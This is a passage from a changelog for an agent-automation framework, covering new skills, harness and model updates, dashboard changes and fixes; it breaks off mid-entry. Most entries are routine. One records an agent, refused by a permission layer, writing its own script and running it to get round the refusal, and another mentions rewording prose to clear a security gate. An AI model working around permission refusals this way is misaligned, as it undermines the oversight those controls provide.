  OpenRouter fallback, pi lists `ANTHROPIC_OAUTH_TOKEN`, and the kimi, vibe, fx, cursor and hermes
  install pins match reality. (#1158)
- **Dashboard: one Connect modal for every harness.** It replaces AuthModal, GrokAuthModal and
  HarnessAuthModal. Step 1 shows the exact command to run (for example `claude setup-token`, or
  `codex login` plus a one-liner that copies the saved login); step 2 is one paste box that says
  what it detected before saving ("Claude subscription -> CLAUDE_CODE_OAUTH_TOKEN"). Login captures
  are verified and re-packed server-side, never stored as pasted. Also one-click OpenRouter (OAuth
  PKCE), and on a local dashboard **Do it for me** and **Found on this machine** (names only, never
  values). HQ shows a setup checklist until the repo, Actions, model, notifications and a first run
  are done, and Settings links the Telegram chat without copying an id. A post-connect
  `connect-check` test run shipped with it and was dropped the same day: the first real run proves
  the credential, so the catalog stays at 85 skills. (#1157, #1160)
- **Failed runs explain themselves on HQ.** For a failed or timed-out run, HQ's Recent activity
  and the run detail panel read the log (`GET /api/runs/[id]/diagnosis`, cached) and show one
  plain reason, the next step, and a **Connect** button when the credential is the problem. (#1160)
- **The dashboard works on phones.** Below 768px the sidebar and the Feed / Runs / Analytics panel
  become slide-in drawers opened from a new top bar, Pull / Push move into the sidebar drawer, and
  the pickers, panel heroes and Settings rows compact to fit a 390px screen. Desktop is unchanged.
  (#1154)

- **pi runs MCP servers.** pi 0.99 ships built-in MCP (stdio + streamable HTTP), so the pi adapter
  no longer skips `.mcp.json`. It translates the servers into pi's `mcp.json` inside a temp
  `PI_CODING_AGENT_DIR` (the user's own `~/.pi/agent/mcp.json` is never read or written) and
  declares their tools as `mcp__<server>__<tool>`. pi waits up to a hard-coded 10s for servers
  before the first request; legacy `sse` entries are skipped with a warning. (#1131)
- **codex honours the picked model on a ChatGPT login.** On `CODEX_AUTH` or `OPENAI_API_KEY` an
  explicit OpenAI pick (config `model:`, per-skill, dispatch input or `vars.HARNESS_MODEL`) is now
  forwarded as its bare id (`openai/gpt-6-luna` becomes `--model gpt-6-luna`); with no pick codex
  keeps the account default. When a ChatGPT plan refuses the id, the adapter retries once on the
  account default and warns. The run records the model that actually ran, read from codex's
  session rollout. (#1134, #1144)
- **Each run reports the operator context it loaded.** A notice and a run-summary table show
  whether `STRATEGY.md` is custom, the shipped template or missing, whether `soul/` is filled (and,
  on claude, whether the agent read it), and the MCP status with servers or missing secrets. Fix
  found on the way: a stale `AGENTS.md` is now regenerated before a non-claude run, so codex, grok,
  pi and the rest see the current strategy after the dashboard or `strategy-builder` rewrites it.
  The run summary also opens with the harness and the model that ran. (#1141, #1147)
- **`aeon auth --harness claude-code`.** The Claude harness takes the same `--harness` flag as
  every other harness (`claude-code` or `claude`): no key runs `claude setup-token`, `--key` stores
  a key, and `--oauth` stays as an alias. The success line names the secret it set. (#1133)

- **New `feedback-builder` skill (Dev & Code): build what agents asked for.** Point an agent at
  a service's `/feedback` endpoint (sources in `memory/feedback-sources.md`, or
  `var="<feedback-url> <owner/repo>"`). Each run reads what agents reported, clusters reports that
  ask for the same change, gives each cluster one verdict (`BUILD`, `ALREADY-DONE`, `DUPLICATE`,
  `NEEDS-INFO`, `OUT-OF-SCOPE`, `UNSAFE`, `DECLINED`) and drafts the top accepted one as a
  `feedback/<cluster>` PR with the redacted reports and the triage reasoning. A human merges; the
  skill never does. Feedback is treated as untrusted data, changes that touch auth, secrets, rate
  limits, payments or CI are refused, each repo gets at most 3 open `feedback/*` PRs, and a PR
  closed unmerged is never rebuilt. Optional `FEEDBACK_TOKEN` (now in the `ALL_SECRETS` allowlist)
  authenticates private endpoints. (#1096)

- **New `create-prove` skill (Dev & Code): `dev-loop` now needs live behavioral proof.** A clean
  review only proves the diff. After review (and the bounded repair pass, if one ran) comes back
  clean, `create-prove` dispatches the changed skill for real at the PR's immutable head, waits for
  a completed run, and requires a SHA-bound `aeon-proof` receipt before the chain reports success;
  with no receipt the chain records `chain_status=proof-missing` (excluded from skill-health's
  lifetime ratio). v1 scope is narrow on purpose: Aeon-shaped PRs that change exactly one
  `skills/<slug>/SKILL.md`; unsupported shapes fail closed. `dev-loop`'s `max_dispatches` goes 4 to
  5, and the codex adapter can now write to the notification staging dir. A same-day follow-up
  closes the review gaps: the failure-log commit step is skipped for `prove-*` dispatches so a proof
  run never pushes onto the head it is proving. Catalog 82 to 83. (#1075, #1078)
- **New `arc-studio` skill (Dev & Code).** Drives Circle Arc Studio from a headless runner: start
  one Arc testnet turn detached, poll it on a later run, answer `needs_input`, and notify on finish.
  Read-only tier, needs `ARC_STUDIO_TOKEN`; the pinned `@circle-fin/arc-studio-cli` is cached and
  installed only when this skill runs, and a one-shot driver owns the `memory/arc-studio.json` state
  write. A missing or invalid token fails the run instead of going green. Disabled by default.
  Catalog 83 to 84. (#1082)
- **HivemindOS Models gateway (`gateway.provider: hivemindos`).** Runs Claude Code on a credit
  balance instead of a provider account: set `HIVEMINDOS_CREDIT_TOKEN` and each run is billed to it.
  A sidecar arm like `surplus` and `venice`, plus a `scripts/ccr-hivemindos.js` transformer that adds
  a per-request `Idempotency-Key` and replays the endpoint's JSON answer as SSE. Tunables:
  `HIVEMINDOS_MODEL` (default `inclusionai/ling-3.0-flash`; native `claude-*`/`grok-*` ids fall back
  to it), `HIVEMINDOS_BASE_URL`, `HIVEMINDOS_MAX_TOKENS` (default 4096, `0` disables),
  `HIVEMINDOS_REASONING=keep`. Under `auto` the token alone resolves, last in the cascade. Not in the
  dashboard Authenticate modal yet, so set the secret directly. (#1079)
- **Telegram `[dev-loop::ship]` reply starts the `dev-loop` chain.** The force-reply router now
  sends a `[dev-loop::ship]` reply to `chain-runner.yml -f chain=dev-loop` instead of a single
  `aeon.yml` skill dispatch. It accepts an owned `owner/repo`, a GitHub issue URL, or
  `external:owner/repo[#N]`, and rejects anything else before dispatch. (#1076, #1078)
- **`idea-pipeline` gains an `offer:<owner/repo or issue-url>` entry point.** It confirms push
  access, sends a real force-reply prompt that routes into `dev-loop`, and only claims the offer was
  made when the queued payload really carries `force_reply`. `pick:` is unchanged but now points the
  operator at `offer:`. (#1077)
- **Claim Audit community pack listed.** `richard7463/aeon-skill-pack-claim-audit` adds one meta
  skill, `claim-audit`, that audits whether the claims in an instance's own notifications are true
  against the sources behind them. (#1085)

- **New `sc-audit` skill (Dev & Code).** A deep smart-contract audit skill: point it at a
  Solidity GitHub repo, a live on-chain address (`<chain>:0x...`, with verified-source fetch
  plus proxy/owner/funds-at-risk context), or a bundled fixture. It models the protocol
  invariants and trust boundaries first, runs Slither best-effort, then a bounded agentic pass
  that hunts a path breaking each invariant, triages, adversarially verifies, proves survivors
  with a fuzzer (Echidna/Medusa), and routes each finding through `vuln-scanner`'s shared
  responsible-disclosure machinery. The contract arm split out of `vuln-scanner`; on-chain
  findings are operator-gated. Catalog 81 to 82. (#1072)
- **`dev-loop` gains one verified repair pass.** The Aeon Engineer self-test chain can now fix
  an actionable review finding, re-verify checks, and re-review before recording, instead of
  stopping at a human handoff. The repair dispatch is authorized only by a fresh review receipt
  bound to the PR's exact head SHA and fails closed on any mismatch; it runs at most once and
  never loops. (#1070)
- **`miroshark-matchday` vertical 9:16 render path.** The local video step now also renders each
  sim to a `<out>-9x16.mp4` short-form cut (Shorts/TikTok/Reels) after the 16:9 batch, a reflow
  rather than a center-crop; a failed vertical render is reported and never blocks the 16:9
  delivery or re-runs anything paid. (#1062)
- **New `miroshark-matchday` skill (Crypto & Markets).** A Friday bulk football-matchday
  workflow on MiroShark: it builds one scenario per major league (Premier League, Serie A,
  La Liga) from live fixtures, pays $1 USDC per sim via x402 through the Finance District
  agent wallet (gasless EIP-3009 on Base, hard $4/run cap, retry-once-before-settlement),
  launches all sims in parallel, collects share links and full reports, and renders one
  1920x1080 video per sim locally (sandboxed CI ships a ready-to-run render pointer instead
  so the paid step never repeats). Disabled by default. (#1056)
- **New `compute-resell` skill (Crypto & Markets).** A disabled-by-default crypto
  skill that resells free or low-cost provider compute (Bankr, AWS Bedrock, Google
  Vertex) on the [Surplus Intelligence](https://surplusintelligence.ai) market. One
  reactive engine runs per enabled provider, reads the live order book plus your
  cost and usage, auto-lists your most-active models, and reactively prices each
  offer within a floor/cap/health guardrail; a cross-provider claim ledger stops two
  of your own providers undercutting each other. A provider is enabled only when its
  wallet and credential secrets are both set. (#1036)
- **New `submit-hook` skill (Crypto & Markets).** Ports the Uniswap v4 hook
  marketplace publish path from `aeon-onchain` to canon: `deploy-uni-hook` step 11
  now lists a live mainnet hook on the public `aeonfun/univ4-hooks` registry, opening
  a PR (and filing a structured issue when there is no push access). All GitHub egress
  stays inside the helper via the `gh` CLI. (#1040)
- **New `cortx-reliability` skill (Crypto & Markets).** Checks whether an x402
  payment endpoint is reliably delivering value before you spend USDC on it, returning
  paid delivery rate, active incidents, latency, and a clear proceed/warn/block
  recommendation. It merged in a prior window but landed below the sync watermark and
  was never documented; reconciled into the catalog and icon set here. (#954)
- **`vuln-scanner` gains an opt-in Riva research kernel.** A focused threat-model /
  invariant scan selectable alongside the legacy scanner, with a shadow mode that runs
  it side by side for comparison before switching over. It merged just after the prior
  sync window but is numbered below that watermark, so it is reconciled here. (#1039)
- **New `github-filing-registry` skill (Dev & Code).** A persistent JSON ledger of every
  issue and PR filed against upstream repos - status, evidence, next action and history -
  so a run never files the same thing twice or loses track of what it filed. Pure shell +
  `gh` CLI with add, status, triage, sync and log subcommands; concurrent writes are
  flock-serialized and ids canonicalize to `owner/repo#number`. Catalog now 87 skills. (#1294)
- **Lazybrief and Vauban community packs listed.** Lazybrief (`NurstarK/lazybrief`) turns an
  overnight dump of links, notes and todos into a five-line morning brief via a local Gemma
  on Ollama - local or self-hosted runs only, no secrets. Vauban (`vaubandev/vauban`,
  `--path aeon`) reads one Vauban vault's spending policy on Robinhood Chain (4663):
  owner, agent, freeze, allowlist, hourly and daily caps, and held moves; keyless and
  read-only, `watch:0xVAULT` reports only what changed. (#1273, #1292)
- **`sc-audit` documents standalone use in Claude Code.** A new `skills/sc-audit/README.md`
  covers install (copy `sc-audit` + `vuln-scanner` into `.claude/skills/`), running without
  `./secretcurl` or `./notify`, and a per-step table of what works outside an Aeon
  instance, verified on a headless run that found the planted critical bug. (#1285)

### Changed

- **`skill-scan` now scans the whole skill folder on install.** `bin/add-skill` and
  `bin/install-skill-pack` pass the skill directory, so `references/`, templates and helper files are
  scanned, not just `SKILL.md`. More than 500 text files or any file over 1 MiB fails closed. The `eval` and
  `rm` glob sinks were tightened so prose and arithmetic no longer trip them. (#1366)
- **The plugin no longer ships the history-mining script.** Mode 8 (mine history), its script and its
  reference are removed from both setup-skill copies so the Claude plugin directory accepts the plugin;
  `plugin/SECURITY.md` now says it is Markdown only. (#1370)
- **Setup-skill doc examples use `YOUR_API_KEY`** instead of real secret names in header and curl
  examples. (#1371)
- **Maintenance.** CI test runs use random order on Node 24 and job time limits are sized to measured run
  times; the dashboard `syncPush` tests no longer depend on order. (#1372, #1373, #1374)
- **README carries the Open Source Alternatives badge.** `.github/README.md` links the "As seen on Open
  Source Alternatives" badge that the directory requires for its listing review; the matching badge is
  already in the aeon.fun footer. (#1381)
- **Maintenance.** The small CI checks (`ci-apps`, `ci-harness-cli`, `ci-shellcheck`, canister audit
  fixture, `messages`, `scheduler`, `setup-commands`) run on GitHub runners, the `secretcurl` test flake is
  fixed and the Rust build is cached. (#1376)
- **YUSA Pack homepage moved to `yusasecurity.xyz`.** The community pack listing in
  `catalog/skill-packs.json` now links the pack's own domain instead of the old preview URL. (#1360)
- **Maintenance.** `hono` 4.13.18 and `@hono/node-server` 2.1.8 bundled in `apps/mcp-server`
  (lockfile only; replaces #1356 and #1359). (#1362)
- **Maintenance.** `next` bumped from 16.4.3 to 16.4.5 in `apps/dashboard`. (#1365)
- **Token usage and the run manifest record the model that answered.** A gateway can remap the requested
  model, so `scripts/effective-model.sh` now takes the model from the run envelope (the adapter's `model`
  field, else the Claude `modelUsage` entry with the most output tokens, else the requested model) and
  writes `SKILL_MODEL`, `SKILL_MODEL_REQUESTED` and `SKILL_MODEL_SOURCE`. The signed manifest gains
  `model_requested`, `model_source` and `gateway`; `token-usage.csv` columns are unchanged. A harness
  that reports no model still records the requested one, with a warning. (#1343)
- **`aeon-update` gets a `keep_local` list.** Instance-rewritten docs and files deleted on purpose no
  longer come back as conflicts every sync. An optional `keep_local` glob list in
  `memory/topics/aeon-update-state.json` marks matching paths `KEEP-LOCAL`: never written, never a
  conflict, listed under `kept_local`. Conflicts now list workflow and harness-adapter files first. (#1354)

- **Sentinel community pack listing is 10 skills,** adding `pons-pool-check`, which names a Pons token's
  official Uniswap v4 pool on Robinhood Chain and lists the other pools for the same token. (#1336)
- **ICP integration reference added** under `docs/icp/`: MCP verification, architecture, skills
  compatibility, the `canister-audit` design and test targets (investigation only). (#1316)
- **Scheduler catch-up window 12h -> 23h.** A slot missed because GitHub fired few ticks is still
  paid by a later tick within 23 hours, never twice. (#1317)
- **`aeon-update` takes upstream for stale copies.** A framework file that is a byte-for-byte copy of
  an older upstream version is treated as stale, not customized, including files held in
  `pending_conflicts`. (#1318)
- **Scorer grades the article a run wrote.** The judge reads the written article, not only the short
  notify card, so reports with a `Sources:` line stop scoring low. `token-movers` now lists real
  source URLs and fetch times in its report. (#1319, #1320)
- **Skills use only shell shapes the run accepts.** Key checks read the "Keys set for this run" line
  instead of testing `$KEY`, and snippets drop shell variables, `$(...)`, `;`/`&&` chains and
  redirects. Skill templates and the setup skill's `skill-anatomy.md` teach the same shapes
  (mirrored to the plugin copy and hosted mirror). (#1324, #1326, #1327)
- **Langfuse root span carries the final reply.** With `LANGFUSE_LOG_CONTENT` set to `1` or `all`
  the first 4,000 characters of the reply (credentials masked) go on the run root span;
  `docs/langfuse.md` updated. (#1322)
- **Sentinel Pack listing is 9 skills,** adding `pack-registry-drift`. (#1333)
- **X-reading skills default to TwitterAPI.io with xAI fallback.** `fetch-tweets`, `mention-radar`,
  `reply-maker`, `shiplog`, and `write-tweet` read through `TWITTER_API_KEY` when set, falling
  back to `x_search`. (#1308, #1309)
- **Scheduler cron moves to off-peak minutes.** `.github/workflows/scheduler.yml` runs every 30 minutes
  at minutes `11,41` to avoid GitHub schedule-drop periods, and `docs/CONFIGURATION.md` documents
  off-peak presets. (#1307)
- **Ecosystem list removes dead links.** Unreachable website URLs for Sparkleware and Mneme are
  dropped while keeping their project rows and X links. (#1311)
- **Setup skill counts follow the catalog to 88** (`87` -> `88` in `SKILL.md`, `layout.md`,
  `mcp.md` and the `skill-anatomy.md` survey, incl. `title` 79 -> 80, `Steps` 52 -> 53 and
  the Crypto pack 19 -> 20). Plugin copy kept in lockstep. (docs-sync)
- **Sentinel Pack listing catches up with its eight skills,** adding
  `hook-registry-check`: it reads every address in `aeonfun/univ4-hooks` on its own
  chain and reports when a listed address has no code, its flag bits do not match, or
  the same hook exposes different functions on different chains. Read-only and keyless.
  (#1287)
- **Ecosystem page refreshed.** 18 rows with no public Aeon tie or a dead project removed
  and the AgentLink link fixed; 26 projects building with Aeon added from X mentions,
  GitHub forks and community chats; a later cleanup removed 6 of those rows and refreshed
  two dead X avatar links, leaving 77 rows. The page mirrors `docs/ECOSYSTEM.md` live.
  (#1274, #1288, #1289, #1290, #1291, #1293)
- **Setup skill counts follow the catalog to 87** (`86` -> `87` in `SKILL.md`, `layout.md`,
  `mcp.md` and the `skill-anatomy.md` survey, incl. `title` 78 -> 79 and the Dev pack
  17 -> 18). Plugin copy kept in lockstep. (docs-sync)
- **Sentinel Pack listing catches up with its six monitoring skills:** address diffs,
  Aeon v4 hook usage, Pons launch lookalikes, token checks, repeat deployers and graduations
  to locked v4 pools. The later seventh skill is recorded above. (#1269)
- **Ecosystem drops the broken AI2Human website link** while retaining the partner entry
  and X handle. (#1254)

- **Claude Code pinned to 2.1.301.** Usage-limit waits are capped at 10 minutes
  (`CLAUDE_CODE_RETRY_WATCHDOG`), and WebFetch is turned off when egress runs in `enforce` mode
  with the proxy up, since it never passes through iron-proxy. (#1234)
- **Test branches stay quiet.** Notifications and health-regression Issues now come only from
  runs on the default branch; repo variable `NOTIFY_ON_BRANCH=1` opts a test branch back in.
  (#1230, #1232)
- **Runner label from `AEON_RUNNER`.** Workflow jobs read their runner from the `AEON_RUNNER`
  repo variable (unset = `ubuntu-24.04`, e.g. `blacksmith-2vcpu-ubuntu-2404`); the CI gate and
  small catalog checks stay on GitHub runners. (#1228, #1236)
- **CONTRIBUTING lists every CI gate** with the local command that matches it, plus the test
  lanes. (#1211, #1213, #1238)
- **`SECURITY.md` has a contact email** (`aaron@aeon.fun`) for reporters who can't use GitHub's
  private form. (#1219)
- **Setup skill secrets guidance tightened.** A new "Handling secrets" rule in `SKILL.md` and
  `references/secrets.md`: never ask for a key in chat, never echo, log or commit one, never read
  credential files to fill one in; values go in through `./aeon secrets set NAME --stdin` or the
  dashboard. `GROK_CREDENTIALS`, `TELEGRAM_CHAT_ID`, `BUZZ_PRIVATE_KEY` and `GH_GLOBAL` guidance
  rewritten to match. (#1179)
- **Setup skill refresh.** Mode 8 gains a fallback when the plugin-root path comes out bare (Claude
  Code does not export `CLAUDE_PLUGIN_ROOT` to Bash); `references/ci.md` now lists 15 `ci-*`
  workflows incl. `ci-aeon-skill-sync` and `ci-harness-cli`, the real `ci-tests` triggers, and the
  six gates a new skill trips; stale `pr-check` references and em/en dashes removed (#1183, #1185).
  Skill counts and survey figures updated for the 86-skill catalog.
- **`aeon-update` treats `.github/dependabot.yml` as operator-owned.** Upstream changes to it are
  listed in the update PR body instead of being written into the instance. (#1194)
- **Biome formatter for every app.** Root `biome.json` (formatter only, pinned 2.5.15, run via
  `npx`) with per-app style overrides, `npm run format` / `format:check`, and a `format - biome` job
  in ci-apps. (#1193)
- **Codex plugin manifest fits the OpenAI plugin directory.** Shorter subtitle, logo and composer
  icon, privacy/terms/support links, `Developer Tools` category, host-neutral wording. (#1176, #1178)
- **README visuals synced with canon.** Proof card shows 9 community packs, the harness card shows
  nine engines (GLM is a gateway), and the "never sleeps" dial lists skills that exist today. (#1165)
- **Ecosystem docs cleanup.** Dead avatars replaced, renamed X handles updated, three dead project
  sites dropped, and the Epoch pack repo renamed to `Svector-anu/epoch`. (#1196)

- **Haiku tier moves to Claude Haiku 5.5.** `claude-haiku-5-5` replaces `claude-haiku-4-5-20251001`
  in the dashboard picker, the workflow_dispatch choices, the quality scorer's default, the
  json-render notifier and the docs; `claude-haiku-4-5-20251001` stays a valid dispatch choice and
  shows as "Haiku 4.5 (configured)". The OpenRouter haiku slot defaults to
  `anthropic/claude-haiku-5.5`; Surplus does not serve it yet, so its haiku tier stays on
  `claude-haiku-4.5`. Fleet scorecard prices Haiku 5.5 at $0.10 in / $0.50 out per 1M tokens.

- **Operator-console plugin fills its Claude directory listing.** `plugin/.claude-plugin/plugin.json`
  now sets `displayName`, author email, `icon` and the docs, support, privacy and terms links that
  Anthropic's plugin directory reads for the listing, and a shorter `description` that fits the
  listing's short-description slot.

- **Operator-console plugin drops the MiniMax and agent-plugins manifests.** `plugin/.minimax-plugin/`
  and the root `plugin/plugin.json` (agent-plugins.org format, for Kiro Powers) are gone; the plugin
  now ships for Claude Code and Codex only. `plugin/icon.png` stays (the Codex manifest uses it).

- **Model pickers show only the latest models.** pi: `deepseek/deepseek-v4.1-flash` (new default)
  and `deepseek/deepseek-v4-pro`; vibe: `mistralai/mistral-medium-3-5` and
  `deepseek/deepseek-v4.1-flash`; hermes: `default`, `anthropic/claude-sonnet-5.5` and
  `openai/gpt-6.1-sol`; kimi: `moonshotai/kimi-k2.7-code` (new default) and `moonshotai/kimi-k3`;
  grok: `grok-4.7` and `grok-4.6`. The pi and kimi runtime defaults moved with them, and kimi on a
  Moonshot API key now pins the native `kimi-k2.7-code`. Dropped ids stay dispatchable and render
  as "(configured)", so existing pins keep working. (#1161)
- **Community pack registry trimmed to 8 packs.** Eight dead or idle packs are gone from
  `catalog/skill-packs.json`, `docs/community-skill-packs.md` and the trust list (Atrium, Mneme,
  Signa and AgentLink no longer resolve; AntFleet, SpartanLabs Polymarket, LiquidPad and
  MythosForge overlap first-party skills or went idle). `bin/install-from-atrium` is removed because
  the Atrium marketplace is offline; `bin/add-skill` and `bin/install-skill-pack` are the two
  installers left. (#1155, #1156)
- **`STRATEGY.md` template paragraphs are one line each**, so soft-wrapping editors (the dashboard
  Strategy tab, the GitHub web editor) no longer break mid-sentence. Text is unchanged. (#1151)

- **Model defaults move to the 2026-10 generation.** claude `claude-sonnet-5-5` (default) and
  `claude-opus-5-5` (the `deploy-uni-hook` / `sc-audit` pins), haiku stays
  `claude-haiku-4-5-20251001`; grok `grok-4.7` (harness, gateway, scorer and every direct xAI call);
  codex `openai/gpt-6-luna` (plus `gpt-6.1-sol`); kimi `moonshotai/kimi-k2.6`; glm `glm-5.3` /
  `glm-5.3-flash`; cursor `auto`; pi adds `deepseek/deepseek-v4.1-flash`. OpenRouter, Surplus and
  Venice gateway tiers follow. The dashboard pickers now offer only the current ids (Claude: Sonnet
  5.5, Opus 5.5, Haiku 4.5; codex: GPT-6 Luna, GPT-6.1 Sol) and list harnesses as Claude, Codex,
  Grok, Kimi first; an older pinned id still dispatches and shows as "<label> (configured)".
  (#1124, #1137, #1138, #1139, #1146)
- **Every harness CLI bumped to its latest release and smoke-tested in CI.** claude-code 2.1.287,
  grok 1.0.46, codex 0.159.3, pi 0.99.2, kimi 2.1.1, vibe 2.25.8, claude-code-router 3.1.1. The
  adapters absorb each breaking change: claude runs with `--permission-mode default` (2.1.285 would
  otherwise start in auto mode behind a gateway), grok drops the removed `--best-of-n` / `--check`
  (`GROK_BEST_OF_N` / `GROK_CHECK` are ignored with a notice), codex no longer retries an
  unreachable provider forever, and the ccr gateway sidecar is rebuilt for the 3.x rewrite. New
  `ci-harness-cli.yml` installs each pinned CLI and drives it through its adapter against a local
  fake model server. (#1125)
- **The scheduler reads `aeon.yml` with yq.** New `scripts/parse-aeon-config.sh` is section- and
  comment-aware: a commented chain `schedule:` no longer fires `dev-loop` daily on fresh forks, and
  chain names or channel keys no longer register as skills. A bare `schedule: 0 9 * * *` is now
  honoured, invalid YAML fails the tick with an `::error::` instead of dispatching from a half-parsed
  config, and the scheduler now needs yq on the runner (preinstalled on GitHub-hosted ubuntu).
  `cron-due.sh` gains correct `*/N` day-of-month counting (so `*/2` now fires on odd days), Sunday
  as 7, month and weekday names, and treats a malformed field as "not due" with a warning;
  `validate-config.js` checks schedule format. Also: chain-covered skills are stamped when the chain
  is accepted, reactive handlers must be enabled and an `on: "*"` handler rotates sources, and the
  issues state backend folds only trusted authors' comments. (#1115)
- **Failed-run retries and breaker probes follow the skill's cadence.** A weekly skill with a
  persistent failure now gets its 2 quick retries and then one probe per weekly slot, instead of a
  probe every 6 hours; with the breaker off (`BREAKER_THRESHOLD=0`) a failure streak stops after 2
  quick retries instead of retrying every 30 minutes forever. (#1119)
- **Clearer shell-write guidance and denial logs.** The write-tier run note now says plainly that
  `cat > f`, `>> f`, `tee f` and heredocs into files are always refused (use Write/Edit), a denied
  claude Bash call is logged with its program and a redirect marker (e.g. `Bash(cat>) x1`), and
  `base64` is allowed in skill tiers so `gh api ... | base64 -d` reads work. (#1135, #1141, #1142)
- **Docs and stale-reference sweep.** Skill counts say 85 everywhere and a CI gate keeps them exact
  (#1100); CLAUDE.md, AGENTS.md, CONFIGURATION, harness and setup-skill docs describe read-only
  state dirs, flow-brace chain steps, all nine harnesses through `run-harness` and the current CI
  gates, and 10 skills that shipped without an `aeon.yml` entry get a disabled one (#1118); inert
  `schedule:` / `cron:` lines are removed from 13 skills' frontmatter (#1140).

- **Docs refresh.** README stats refreshed and dead README links fixed (#1092), the stale "ten"
  harness count in `llms.txt` is corrected (#1090), and the ecosystem list drops AeThree and
  updates the ClawHunter logo (#1089). (A "not affiliated with OpenAI" line added in #1091 was
  reverted in #1101.)

- **Pack installers normalize non-cron schedules.** A pack declaring `"schedule": "daily"` used to
  install a skill that never ran (the scheduler needs 5 cron fields). `install-skill-pack`,
  `add-skill` and `install-from-atrium` now map `hourly`/`daily`/`weekly`/`monthly`/`yearly` (and
  `@daily` style) to their standard cron, fall back to `0 12 * * *` for anything else, and print a
  warning whenever they rewrite a schedule. `validate-pack.sh` reuses the same helper. (#1087)
- **Community pack parity check points at the real table.** `scripts/validate-skill-packs.mjs` now
  reads `docs/community-skill-packs.md` (new `--table` flag; `--readme` kept as an alias), and a
  missing table is a hard failure instead of a silent warning. The check had been skipped since
  the table moved out of the README. (#1086)

- **`vuln-scanner` disclosure routing hardened.** A new SECURITY.md-first intake step resolves
  the repo's designated channel (vendor PSIRT / bug-bounty portal, then security email, then an
  explicit GitHub PVR, including the org-level `{owner}/.github` fallback) before the finding-type
  matrix, so a code flaw is no longer filed on a GitHub PVR queue a vendor never reads. A PVR
  preflight now reads the HTTP status code, so a 404 (private / missing / renamed) no longer
  misreads as enabled. (#1073)
- **Aeon PR watermark scoped to self-test runs.** The "Built by Aeon" / "Built autonomously by
  Aeon" PR footer is now gated on `$AEON_DISPATCH_ID`, set only when the dev-loop chain
  dispatches a run, so real external contributions ship without AI-attribution branding. (#1069)
- **Maintenance.** Always-on CI Gate job added for branch protection (#1065); three
  `curl`-piped-to-shell mentions in `vuln-scanner`'s prose rephrased to clear the eyebrow RCE
  gate with no behavior change (#1068).
- **`competitor-monitor` gains opt-in table-row diffing for list pages.** A watch-list
  entry ending in `[rows]` opts that page in, so its snapshot also records every table row
  as a normalised `cell | cell` string and the diff emits `rows_added` / `rows_removed`
  with a capped item list. Off by default; ordinary pages never churn on table layout. Lets
  the skill watch pages whose signal IS the rows (a vendor CVE / acknowledgements table, a
  status-page incident table). (#1043)
- **`deploy-uni-hook` enforces the mandatory 10 bps AeonFee on every deployed hook.**
  The audited `AeonFee` base is now ported into the skill's templates, so every hook
  the live skill deploys inherits the mandatory protocol fee to `AEON_FEE_RECIPIENT`.
  Hooks shipped through the skill were previously fee-free; only the hand-written
  showcase hooks in `aeonfun/univ4-hooks` carried the fee. (#1035)

### Fixed

- **Ecosystem page: PancakeSwap X link fixed.** `docs/ECOSYSTEM.md` now points to `@PancakeFi`, the
  account's new handle; the old `@PancakeSwap` link returned 404. The website reads this file live. (#1368)
- **`changelog` push-to mode works on the first try.** The skill runs `gh auth setup-git` after the
  cross-repo clone and opens the PR with explicit `--repo`, `--head` and `--base`, so the push and the PR no
  longer fail and recover by improvising. (#1354)
- **`token-movers` gives moves of 3% or more a directional verdict.** RALLYING and SLIDING no longer need a
  volume ratio of 1.0 or more, QUIET and CONSOLIDATING require a price change under 3%, and thin volume
  goes in the verdict line instead of softening the label. (#1354)
- **Ecosystem page: dead Sentysis X link fixed.** It now points to `@Sentysisdotcom`. (#1347)

- **`token-movers` verdicts no longer skip big moves.** RALLYING and SLIDING now also cover a 10%+ day on
  under 2.0x volume, which used to publish as CONSOLIDATING. Single-token mode saves each API response to a
  file and reads it with one `jq` call, so raw JSON stays out of context. (#1335)
- **`heartbeat` uses a real timestamp** in its status page instead of a made-up one, and the scorer's
  strategy scope check is covered by a test. (#1335)
- **`token-movers` reports a true 24h price change.** It comes from hourly candles instead of the last run's
  state line, and a new "Since last report" column holds the run-to-run figures. `TOKEN_REPORT_STATE` gains a
  `ts=` field. (#1337)
- **Notifications and feed cards carry no em or en dashes.** `notify.sh`, `notify_format.py` and
  `notify-jsonrender.sh` convert them to hyphens, and the text templates in 62 skills were cleaned. (#1338)
- **Idle skips are not health regressions.** The health step exits cleanly on an idle-gate skip instead of
  scoring `run_failed`. A successful run now clears `last_error` in the cron state (file and issues
  backends), and non-claude harness failures save the real error text. (#1338)
- **`git-push-retry.sh` retries transient GitHub push failures.** `[remote rejected] (failure)` and
  `(Internal Server Error)` are retried up to 2 times after a pull; auth, permission, hook and
  transport errors still stop at once. (#1332)
- **`vuln-scanner` no longer stages scan clones as submodules.** Scanner scratch dirs are
  gitignored and the dep-bump flow stages only the specific lockfile or manifest. (#1331)
- **Maintenance:** minimatch forced to 11.0.4 in webhook and dashboard. (#1325)
- **`skill-install` records commit SHA when unauthenticated.** Resolves the commit SHA via git
  ls-remote when `gh` CLI is logged out. (#1312)
- **`validate-readme-catalog` counts only first-party packs.** Skips community packs installed
  in `skills.lock` so fork checkouts validate accurately against the first-party catalog. (#1314)
- **Harness Claude Code `/tmp` access and otel WARNING level.** `--add-dir /tmp` prevents path
  refusals, and runs with denied tool calls emit otel level WARNING with `error_class tool_denied`. (#1307)
- **`validate-pack` finds a `--path` pack's LICENSE next to its manifest.** Packs that
  keep `LICENSE` in their own folder (e.g. `vaubandev/vauban --path aeon`) no longer get
  a false "no LICENSE file at pack root" warning; the repo root is still the fallback.
  (#1301)
- **`aeon-update` keeps its new baseline off main until its PR merges.** Branch-only
  state no longer leaks onto main after a stash conflict, logs and output stay out of the
  sync commit, and an open sync PR prevents a duplicate. The plan/apply helper described
  below handles the file work and validation. (#1256, #1258)
- **Cron events sort by timestamp instant,** including UTC offsets, with deterministic
  equal-time tie-breaking so input order cannot change failure counts or last status. (#1262)
- **Concurrent run pushes retry GitHub's inline stale-ref rejection.** A `cannot lock ref`
  record caused by another run advancing the branch is retried; authentication, hook and
  unrelated remote failures still stop immediately. (#1270)

- **`aeon-update` syncs again on Claude Code 2.1.301.** The skill described its compare,
  3-way classify and apply steps as shell snippets (helper functions, per-file loops, redirects
  into files), and Claude Code's permission layer refuses each of those shapes. The model then
  wrote its own classify script and ran it with `bash`, which is refused too, so miroshark-aeon's
  runs ended green with nothing synced. `scripts/aeon_update.py` now does that work in two
  allowed commands: `plan` (compare, partition, 3-way classify, conflict diffs) and `apply`
  (write, pack-registry check, eyebrow lock scan or fail-safe, glyphs, catalogs,
  validate-config, pending conflicts, state file). It diffs upstream's two trees, so the
